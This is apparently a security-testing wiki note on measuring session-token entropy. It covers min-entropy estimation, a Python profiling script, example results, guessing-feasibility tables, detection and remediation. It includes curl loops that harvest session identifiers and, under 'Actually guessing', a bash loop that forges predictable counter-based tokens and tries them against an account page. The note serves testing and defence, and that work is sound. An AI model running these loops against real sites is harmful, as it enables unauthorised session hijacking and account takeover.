# Session Token Entropy Testing

Measuring the randomness of a session identifier from outside the application is a bounded exercise: a sample can prove that a token is guessable, but no amount of statistical testing can prove that one is not.

> [!warning] Authorised use only
> Harvesting identifiers means creating hundreds or thousands of real sessions, which fills session tables, triggers rate limiting and lockouts, and can degrade a production service. Actually *guessing* an identifier means attempting to enter live accounts belonging to other people. Collect only within a scope you have written authorisation for, agree the request volume in advance, keep the harvested file treated as a credential store, and never run a guessing attack against identifiers you have not been explicitly authorised to attempt.

---

## Overview

The requirement is stated plainly in the OWASP Session Management Cheat Sheet: "Session identifiers must have at least `64 bits` of entropy to prevent brute-force session guessing attacks", and "when using hexadecimal encoding, a session ID must be at least 16 hexadecimal characters long to achieve the required 64 bits of entropy". It adds the caveat that decides most real assessments: "if any part of the session ID is fixed or predictable, the effective entropy is reduced."

That last sentence is the job. A tester cannot open the generator, so the only available evidence is a sample of its output, and a sample can answer exactly one question well: **does this token contain structure?** Structure — a fixed prefix, an embedded counter, a timestamp, a user identifier, a checksum — collapses the effective search space and is visible in a few hundred samples. Its *absence* proves nothing at all, because a cryptographic hash of a completely predictable input is statistically indistinguishable from a cryptographically random value.

This asymmetry is not a limitation to work around; it is the finding to write down. Black-box entropy testing produces one of two verdicts:

| Verdict | Evidence | What you can say |
| --- | --- | --- |
| **Insufficient entropy** | Duplicates, low per-position entropy, decodable structure, correlated deltas | A concrete, demonstrable finding with a feasibility calculation |
| **No structure observed** | A clean sample at full alphabet entropy | *Not* "the tokens are secure" — only that a black-box sample cannot distinguish this generator from a strong one; the generator itself must be confirmed by source or configuration review |

> [!note] Scope of this note
> [[Weak-Randomness-and-Token-Prediction]] owns the generators — Mersenne Twister, LCGs, `uniqid()`, `Math.random()`, state recovery, seed enumeration, and the per-language source greps. **This note owns the black-box measurement practice for session identifiers specifically: how to collect a usable sample, how to strip the encoding layers, which statistic to compute, and how to turn the number into a feasibility statement a client will act on.** When measurement says "structured", go there for prediction. [[Session-Management-Vulnerabilities]] carries this as test cases 1 and 7.

---

## How It Works

### Which "entropy" you are measuring

Three different quantities get called entropy, and only one of them is the security-relevant one:

| Quantity | Definition | Use |
| --- | --- | --- |
| **Shannon entropy** | Average surprise, `-Σ p·log₂ p` | Describes a distribution; over-optimistic for guessing, because an attacker attacks the *most likely* value first |
| **Min-entropy** | `-log₂(p_max)` — driven entirely by the single most probable outcome | The right measure for guessing resistance; this is what NIST SP 800-90B estimates |
| **Nominal length** | `characters × log₂(alphabet)` | The theoretical ceiling only; a 32-character hex token is *at most* 128 bits and may be far less |

Report min-entropy against the nominal ceiling. A 32-hex-character identifier measuring 33 bits of min-entropy is a finding whose size is immediately obvious; "the token has low entropy" is not.

The estimator worth knowing is NIST SP 800-90B's **Most Common Value (MCV)** estimate. For `n` observations of a symbol, take the frequency of the most common value `p̂`, form a 99% upper confidence bound

```text
p_u = p̂ + 2.576 · sqrt( p̂·(1 − p̂) / (n − 1) )
```

and report `-log₂(p_u)`. It is conservative by design, cheap to compute per character position, and — unlike a battery of pass/fail statistical tests — produces a number you can put into a feasibility calculation.

### Sample size, and what a small sample can and cannot show

With `n` samples the MCV bound cannot exceed roughly `log₂(n)` bits per position, so a 400-token sample over a 16-symbol alphabet saturates well below the theoretical 4 bits per character. That is fine: you are not trying to certify the generator, you are trying to find positions that are *conspicuously* worse than their neighbours. Practical guidance:

- **50 tokens**: enough to spot sequential values, shared prefixes and duplicates. Enough for a triage verdict of "obviously broken".
- **400–1,000 tokens**: enough for per-position analysis and for a collision check to mean something.
- **Several thousand**: needed before any claim about subtle bias, and usually not worth the traffic. If the answer is not visible at 1,000, the question has moved from measurement to source review.

Collect across a **window**, not in one burst, and from **more than one account**. Tokens minted in the same second by a time-seeded generator share a prefix that a burst-collected sample will show and a spread-collected one will not — and the reverse trap exists too, where a burst hides per-account structure.

### The decoding problem — the step everyone skips

Modern session cookies are rarely raw identifiers. Measure the wrong layer and every number is wrong:

| Wrapper | Shape | What to measure |
| --- | --- | --- |
| URL-encoded | `s%3AxK9…` | Decode first |
| Signed cookie (`cookie-signature`, as used by express-session) | `s:<sid>.<base64 HMAC>` | The `<sid>` only — the signature is deterministic given the sid and adds no entropy |
| Flask session cookie | `<base64 payload>.<timestamp>.<signature>` | The payload is *data*, not an identifier; the entropy question is about whatever session key is inside it |
| Rails `_session_id` cookie store | Base64 payload plus HMAC | Same: the payload is serialised state |
| JWT | `header.payload.signature` | Not a random identifier at all — the security question is signature validation, not entropy. See [[JSON-Web-Tokens(JWT)]] |
| Base64 / base64url of raw bytes | 24 chars for 16 bytes, 43 for 32 | Decode to bytes and measure per byte |
| Hex | 2 chars per byte | Measure per character at 4 bits, or decode to bytes |

Always print one decoded token before analysing a thousand. It takes five seconds and it is the difference between a real finding and a wrong one.

### What the statistical batteries actually tell you

The four classic RNG tests — monobit, poker, runs and long-runs — originate in FIPS 140-1 and FIPS 140-2 and have been superseded for this purpose by the NIST SP 800-22 test suite. **Burp Sequencer** is the standard interactive tool for running character- and bit-level tests over a captured token sample and is worth using whenever Burp is in the toolchain; note that **Burp Suite is not installed in this environment**, so the scripted approach below is the working path here.

Every one of these batteries shares the ceiling described in the Overview: they detect bias, not predictability. MT19937 passes essentially all of them and is fully predictable from its output. Treat a clean statistical result as "no structure observed", never as "secure".

---

## Finding It

### Collecting a sample

The cheapest source is whatever endpoint issues a session identifier to an unauthenticated visitor, because it needs no credentials and creates no account state:

```bash
# 400 identifiers from the anonymous session issuer. Adjust the cookie name.
for i in $(seq 1 400); do
  curl -s -o /dev/null -D - https://target.example/ \
    | grep -oiP 'PHPSESSID=\K[^;]+'
done > tokens.txt
```

Where identifiers are only issued at authentication, log in repeatedly with an account you control, spacing the requests to stay inside the agreed rate:

```bash
for i in $(seq 1 400); do
  curl -s -o /dev/null -D - -d "user=$U&pass=$P" https://target.example/login \
    | grep -oiP 'SESSIONID=\K[^;]+'
  sleep 0.4
done > tokens.txt
```

Collect the **other** cookies too. Remember-me, CSRF, tracking and "guest cart" cookies are frequently generated by a different, weaker code path than the hardened session cookie, and a predictable persistent-login cookie is a full authentication bypass — see [[Brute-forcing-a-Stay-Logged-In-Cookie]].

### The profiler

```python
#!/usr/bin/env python3
"""sidprofile.py - profile harvested session identifiers.
Reports: shape, collisions, NIST SP 800-90B MCV min-entropy, compressibility,
and the resulting brute-force feasibility at a stated guess rate."""
import sys, math, zlib, collections

def mcv_min_entropy(symbols, n):
    """NIST SP 800-90B 6.3.1 Most Common Value estimate, per symbol."""
    if n < 2:
        return 0.0
    pmax = max(collections.Counter(symbols).values()) / n
    pu = min(1.0, pmax + 2.576 * math.sqrt(pmax * (1 - pmax) / (n - 1)))
    return -math.log2(pu)

toks = [l.strip() for l in open(sys.argv[1]) if l.strip()]
rate = float(sys.argv[2]) if len(sys.argv) > 2 else 1e4   # guesses/second
n = len(toks)
lens = collections.Counter(map(len, toks))
alpha = sorted(set("".join(toks)))
print(f"samples          : {n}   distinct: {len(set(toks))}")
print(f"length(s)        : {dict(lens)}")
print(f"alphabet         : {len(alpha)} symbols  {''.join(alpha)[:64]}")

dupes = [t for t, c in collections.Counter(toks).items() if c > 1]
print(f"repeated tokens  : {len(dupes)}" + ("   <-- FINDING" if dupes else ""))

L = min(lens)
per_pos = [mcv_min_entropy([t[i] for t in toks], n) for i in range(L)]
total = sum(per_pos)
weak = [i for i, h in enumerate(per_pos) if h < 1.0]
print(f"min-entropy (MCV): {total:6.1f} bits over {L} positions"
      f"   [theoretical max {L*math.log2(len(alpha)):.1f}]")
print(f"positions < 1 bit: {weak if weak else 'none'}")

raw = "".join(toks).encode()
print(f"gzip ratio       : {len(zlib.compress(raw,9))/len(raw):.3f} "
      f"(≈1.0 = incompressible)")

eff = min(total, L * math.log2(len(alpha)))
secs = (2 ** (eff - 1)) / rate
print(f"@{rate:g} guesses/s   : 50% hit after 2^{eff-1:.1f} tries = {secs:.3g} s "
      f"({secs/31557600:.3g} years)")
```

Reading the output:

- **`repeated tokens` above zero** is an immediate, unarguable finding. Two users sharing an identifier is a cross-account access bug regardless of any entropy number.
- **`positions < 1 bit`** localises structure. A run of low positions at the start is a version tag or a timestamp; at the end, a checksum; scattered, an encoding artefact you have failed to strip.
- **`gzip ratio`** must be judged against the alphabet's floor, not against 1.0. Hex text compresses to about 0.5 even when perfectly random, because each character carries 4 bits in an 8-bit byte. A hex sample compressing to 0.33 has real redundancy.
- **`min-entropy (MCV)`** is capped by sample size, so compare it to the theoretical maximum on the same line rather than to 64 or 128 in the abstract.

### The other checks the profiler does not do

```bash
# Is the token a decodable structure? Try the obvious layers on ONE sample.
head -1 tokens.txt | python3 -c "import sys,base64,urllib.parse as u; \
t=u.unquote(sys.stdin.read().strip()); print(repr(t)); \
print(repr(base64.b64decode(t + '=='*3, validate=False)))" 2>/dev/null

# Do tokens from two different accounts share a region?
diff <(cut -c1-16 alice_tokens.txt | sort -u) <(cut -c1-16 bob_tokens.txt | sort -u) | head

# Are consecutive tokens numerically adjacent? (works when the token is an integer or hex)
sort -u tokens.txt | head -20
python3 -c "
ts=[int(l.strip(),16) for l in open('tokens.txt')]
ds=sorted(b-a for a,b in zip(sorted(ts),sorted(ts)[1:]))
print('min/median/max delta:', ds[0], ds[len(ds)//2], ds[-1])" 2>/dev/null
```

And the checks that need no statistics at all: does the token contain the username, the email, the user id, a base64-encoded timestamp, or the string `admin` when you log in as an administrator? Decode before you measure.

---

## Exploitation

### Three verified profiles

All three runs below were produced on this machine (PHP 8.4.22, Python 3.13.14), 400 samples each, at an assumed guess rate of 100,000 per second.

**1 — PHP's own session identifiers** (`session.sid_length=32`, `session.sid_bits_per_character=4`, i.e. a 128-bit nominal identifier from PHP's CSPRNG):

```text
samples          : 400   distinct: 400
length(s)        : {32: 400}
alphabet         : 16 symbols  0123456789abcdef
repeated tokens  : 0
min-entropy (MCV):   97.3 bits over 32 positions   [theoretical max 128.0]
positions < 1 bit: none
gzip ratio       : 0.580 (≈1.0 = incompressible)
@100000 guesses/s   : 50% hit after 2^96.3 tries = 9.88e+23 s (3.13e+16 years)
```

**2 — `md5(uniqid())`**, a genuinely weak token: a hex-encoded microsecond timestamp with roughly twenty bits of variable entropy, run through MD5:

```text
samples          : 400   distinct: 400
length(s)        : {32: 400}
alphabet         : 16 symbols  0123456789abcdef
repeated tokens  : 0
min-entropy (MCV):   98.3 bits over 32 positions   [theoretical max 128.0]
positions < 1 bit: none
gzip ratio       : 0.578 (≈1.0 = incompressible)
@100000 guesses/s   : 50% hit after 2^97.3 tries = 1.92e+24 s (6.09e+16 years)
```

**The weak generator scored marginally *higher* than the strong one.** This is the ceiling described at the top of this note, demonstrated: MD5 destroys all visible structure, so every statistic agrees the token is excellent while the real search space is about twenty bits — brute-forceable in under a second. No statistical test, no sample size, and no tool can separate these two cases. Only knowing the generator can, which is what [[Weak-Randomness-and-Token-Prediction]] is for.

**3 — a structured token**, `base64("v2|<user_id>|<counter>|<md5 prefix>")`, which is the shape measurement *does* catch:

```text
samples          : 400   distinct: 400
length(s)        : {32: 400}
alphabet         : 42 symbols  0123458=ABDEFGIJMNOQRTUVWXYZcdghijklmnwxyz
repeated tokens  : 0
min-entropy (MCV):   33.5 bits over 32 positions   [theoretical max 172.6]
positions < 1 bit: [0, 1, 2, 3, 4, 5, 6, 7, 8, 10, 11, 12, 13, 14, 19, 31]
gzip ratio       : 0.329 (≈1.0 = incompressible)
@100000 guesses/s   : 50% hit after 2^32.5 tries = 6.13e+04 s (0.00194 years)
```

Sixteen of thirty-two positions carry under one bit, the alphabet is a base64 subset rather than a full one, and compressibility is far below the base64 floor. Decoding one sample explains all of it at once:

```text
$ base64 -d <<< 'djJ8MTAwMXwyMDAwMDB8MDNlNmM2MTY='
v2|1001|200000|03e6c616
```

And re-profiling the decoded form confirms the structure rather than the encoding was responsible:

```text
samples          : 400   distinct: 400
length(s)        : {23: 400}
alphabet         : 18 symbols  0123456789abcdefv|
min-entropy (MCV):   33.0 bits over 23 positions   [theoretical max 95.9]
positions < 1 bit: [0, 1, 2, 3, 4, 5, 7, 8, 9, 10, 14]
```

The counter field means the *next* identifier is `200400`, and the trailing eight characters are `md5(counter)[:8]`, so it is not merely low-entropy — it is deterministic. That is a session-prediction finding, not an entropy finding, and it should be reported as one.

### Turning bits into a sentence the client will act on

Guessing does not target one identifier; it targets *any* live one. With `E` bits of effective entropy, `V` valid sessions in existence, and `R` guesses per second, the expected time to land on a live session is approximately `2^E / (V · R)`.

At the OWASP cheat sheet's stated assumptions — 10,000 guesses per second, 100,000 valid concurrent sessions — this yields:

| Effective bits | 1 live session | 1,000 live | 100,000 live |
| --- | --- | --- | --- |
| 32 | 4.97 days | 7.16 min | 4.29 s |
| 40 | 3.48 years | 1.27 days | 18.3 min |
| 48 | 892 years | 326 days | 3.26 days |
| 56 | 2.28 × 10⁵ years | 228 years | 2.28 years |
| 64 | 5.85 × 10⁷ years | 5.85 × 10⁴ years | **585 years** |
| 80 | 3.83 × 10¹² years | 3.83 × 10⁹ years | 3.83 × 10⁷ years |
| 128 | 1.08 × 10²⁷ years | 1.08 × 10²⁴ years | 1.08 × 10²² years |

The bottom-right-hand corner of the 64-bit row is the cheat sheet's own worked example: "an attacker can expect to spend approximately 585 years to successfully guess a valid session ID, assuming the attacker can try 10,000 guesses per second with 100,000 valid simultaneous sessions available."

Two things follow that matter when writing the report. First, **popularity is an attack multiplier**: the same identifier length is a hundred thousand times weaker on a busy site than on a quiet one, so entropy requirements must be set for the peak concurrent session count, not the average. Second, `R` is a property of the *defences*, not of the generator — rate limiting, per-IP throttling and invalid-session lockout are what keep `R` at 10,000 rather than 10,000,000, which is why [[Rate-limiting]] belongs in this finding's remediation.

### Actually guessing, when the numbers say it is feasible

Only with explicit authorisation, and only after establishing the identifier's structure:

```bash
# Where a counter field was recovered, the search is enumeration, not brute force.
for c in $(seq 200400 200500); do
  tok=$(python3 -c "
import base64,hashlib,sys
c=sys.argv[1]
print(base64.b64encode(f'v2|1001|{c}|{hashlib.md5(c.encode()).hexdigest()[:8]}'.encode()).decode())" "$c")
  code=$(curl -s -o /dev/null -w '%{http_code}' -b "SID=$tok" https://target.example/account)
  [ "$code" = "200" ] && echo "HIT $c -> $tok"
done
```

Stop at the first hit. One valid identifier is a complete proof; continuing turns a demonstration into mass unauthorised access to real accounts.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Authentication | Complete bypass without credentials — a guessed identifier is indistinguishable from a legitimate login, and MFA never enters the picture |
| Scale | Unlike phishing or XSS, guessing needs no victim interaction and hits whichever account it lands on; on a busy site that is a continuous supply |
| Confidentiality / Integrity | High — full access to whatever the landed-on session can reach, including administrative sessions if any are live |
| Detectability | Moderate for naive brute force (a wall of rejected identifiers), near zero for structured prediction, which produces only valid requests |
| Severity | **Critical** where identifiers are predictable or sequential; High where effective entropy is under roughly 48 bits; Informational where only the nominal length is short but no structure is observable |
| Primary CWEs | [CWE-330](https://cwe.mitre.org/data/definitions/330.html), [CWE-331](https://cwe.mitre.org/data/definitions/331.html), [CWE-6](https://cwe.mitre.org/data/definitions/6.html), [CWE-340](https://cwe.mitre.org/data/definitions/340.html) |
| OWASP WSTG | WSTG-SESS-01 |
| OWASP Top 10 | A07:2021 — Identification and Authentication Failures; A02:2021 where a weak PRNG is the root cause |

---

## Detection

### Guessing is loud if you count the misses

Brute-force session guessing is the one attack in this module with a clean server-side signature: a stream of requests presenting identifiers the server has **never issued**. Counting those requires the server to be able to say "never issued", which means keeping tombstones for destroyed sessions — otherwise every expired session looks like an attack and every attack looks like an expiry.

```text
session.unknown_id  ip=203.0.113.9  count_60s=812  ua="python-requests/2.32"
```

Alert thresholds worth setting:

| Signal | Threshold shape |
| --- | --- |
| Unknown-identifier requests per source IP | More than a handful per minute is never legitimate browsing |
| Unknown-identifier ratio across the whole site | A step change indicates a distributed attempt even when no single IP stands out |
| Requests presenting identifiers of the wrong *shape* (length, alphabet) | Cheap to check, near-zero false positives, catches naive tooling immediately |
| One client cycling many different identifiers on one connection | The literal shape of a guessing loop |
| Sudden burst of anonymous session creation from one source | Somebody is harvesting a sample — this is the reconnaissance step described above |

Structured prediction defeats all of these, because every guess is well-formed and most are correct. That case is caught only by anomaly detection on the *session* — a session whose IP, User-Agent or behaviour changes abruptly — which is the same detection described in [[Session-Fixation]].

### Detect the defect before the attack

The reliable control is a build-time one: assert in the test suite that identifiers come from the platform CSPRNG, are of the configured length, and are distinct across a large batch. A generated-token duplicate check over 100,000 values runs in a second and catches an entire class of regression.

---

## Remediation

### 1. Use the platform CSPRNG, and nothing else

```php
<?php
$id = bin2hex(random_bytes(32));                     // 256 bits, hex-encoded
```

```python
import secrets
sid = secrets.token_urlsafe(32)                      # 256 bits, URL-safe base64
```

```javascript
const sid = require('crypto').randomBytes(32).toString('base64url');
```

```java
byte[] b = new byte[32];
java.security.SecureRandom.getInstanceStrong().nextBytes(b);
```

Never `rand()`, `mt_rand()`, `uniqid()`, `random.random()`, `Math.random()` or `new java.util.Random()`. The catalogue of why, with the state-recovery attacks, is in [[Weak-Randomness-and-Token-Prediction]].

### 2. Prefer the framework's session layer over a hand-rolled identifier

The framework has already made these decisions and had them reviewed. In PHP, the relevant configuration is:

```ini
session.sid_length             = 32   ; 32 characters ...
session.sid_bits_per_character = 4    ; ... at 4 bits each = 128 bits
session.use_strict_mode        = 1    ; reject identifiers the server never issued
```

Both of those `sid_*` values are the documented PHP defaults, so an unmodified PHP install already issues 128-bit identifiers; the finding, when there is one, is almost always a hand-written token generator sitting alongside them.

### 3. Size for the peak concurrent session count

64 bits is the OWASP floor; 128 bits is the number to specify, because it makes the `V` term in the feasibility formula irrelevant for any plausible site. There is no operational cost to the extra bytes.

### 4. Keep the identifier meaningless

The cheat sheet is explicit that "the session ID content (or value) must be meaningless to prevent information disclosure attacks". No user id, username, email, role, tenant, timestamp, sequence number or checksum — not even encrypted or hashed, because any embedded structure narrows the search space and any embedded identity turns a token leak into a data leak. Store the mapping server-side; that is what the session store is for.

### 5. Keep `R` small — rate-limit the guessing

Throttle by source on requests bearing unknown identifiers, and make the response to an unknown identifier constant-time and constant-shape so the attacker cannot distinguish "expired" from "never existed". See [[Rate-limiting]] and [[Brute-Force-Protection-Rate-Limiting]].

### 6. Shrink the window

Rotating the identifier at privilege transitions ([[Session-Fixation]]) and enforcing idle and absolute timeouts ([[Logout-and-Session-Timeout-Testing]]) both reduce the number of simultaneously valid identifiers, which is the `V` term — the only variable in the feasibility formula that operations can influence after deployment.

### 7. Apply all of the above to *every* token

Password-reset links, email-verification codes, invitation tokens, API keys, unsubscribe links, signed download URLs and remember-me cookies are all session identifiers wearing different names, and they are usually generated by different code than the session layer. Harvest and profile each one separately.

---

## References

- [OWASP Cheat Sheet — Session Management: Session ID Length, Entropy and Value](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [OWASP WSTG — 4.6.1 Testing for Session Management Schema (WSTG-SESS-01)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/01-Testing_for_Session_Management_Schema)
- [NIST SP 800-90B — Recommendation for the Entropy Sources Used for Random Bit Generation](https://csrc.nist.gov/pubs/sp/800/90/b/final)
- [NIST SP 800-22 Rev. 1a — A Statistical Test Suite for Random and Pseudorandom Number Generators](https://csrc.nist.gov/pubs/sp/800/22/r1/upd1/final)
- [CWE-330 — Use of Insufficiently Random Values](https://cwe.mitre.org/data/definitions/330.html)
- [CWE-6 — J2EE Misconfiguration: Insufficient Session-ID Length](https://cwe.mitre.org/data/definitions/6.html)
- [PortSwigger — Burp Sequencer](https://portswigger.net/burp/documentation/desktop/tools/sequencer)
- [PHP Manual — Session runtime configuration (`session.sid_length`, `session.sid_bits_per_character`)](https://www.php.net/manual/en/session.configuration.php)
- [PHP Manual — `random_bytes()`](https://www.php.net/manual/en/function.random-bytes.php)
- [Python documentation — `secrets` — Generate secure random numbers for managing secrets](https://docs.python.org/3/library/secrets.html)

---

## Related

- [[Weak-Randomness-and-Token-Prediction]] — the generators themselves, state recovery and seed enumeration; go there when measurement says "structured".
- [[Session-Management-Vulnerabilities]] — test cases 1 and 7, which this note expands into a measurement procedure.
- [[Session-Management/Session-Management|Session Management]] — the session-identifier requirements this note tests against.
- [[Session-Fixation]] — identifier rotation, which reduces the number of simultaneously valid tokens.
- [[Logout-and-Session-Timeout-Testing]] — expiry, the other control on how many identifiers are live at once.
- [[Brute-forcing-a-Stay-Logged-In-Cookie]] — a worked example of a weakly derived persistent cookie being forged.
- [[Rate-limiting]] — the control that determines the guess rate in the feasibility calculation.
- [[Brute-Force-Protection-Rate-Limiting]] — throttling and lockout design for credential and token guessing.
- [[JSON-Web-Tokens(JWT)]] — why a JWT is not an identifier to profile, and what to test instead.
- [[Cryptographic-Vulnerabilities]] — the wider crypto-failure taxonomy this sits inside.
- [[Types-of-Session-Hijacking]] — prediction and brute force as one route among several to owning a session.
